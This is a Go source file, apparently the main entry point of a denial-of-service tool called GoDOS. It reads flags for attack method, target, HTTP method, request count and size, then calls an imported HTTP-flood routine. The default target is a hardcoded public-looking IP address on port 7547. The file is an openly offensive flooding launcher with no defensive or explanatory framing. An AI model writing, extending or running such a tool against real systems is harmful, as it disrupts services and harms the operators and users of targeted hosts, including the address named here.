package main

import (
	"flag"
	"fmt"
	"os"

	"github.com/cowsaymoe/GoDOS/cmd/httpFlood"
)

func main() {
	attackmethod := flag.String("m", "HTTP", "Attack method")
	target := flag.String("t", "http://184.56.143.202:7547/", "Target")
	httpmethod := flag.String("ht", "GET", "HTTP method")
	requests := flag.Int("r", 1000, "Number of requests")
	reqsize := flag.Int("s", 20, "Request size")
	flag.Parse()

	fmt.Println("Hello, World!")

	// check for attack type
	if *attackmethod == "HTTP" {
		httpFlood.HTTPflood(*target, *httpmethod, *requests, *reqsize)
	} else {
		print("Invalid attack type")
		os.Exit(1)
	}
}
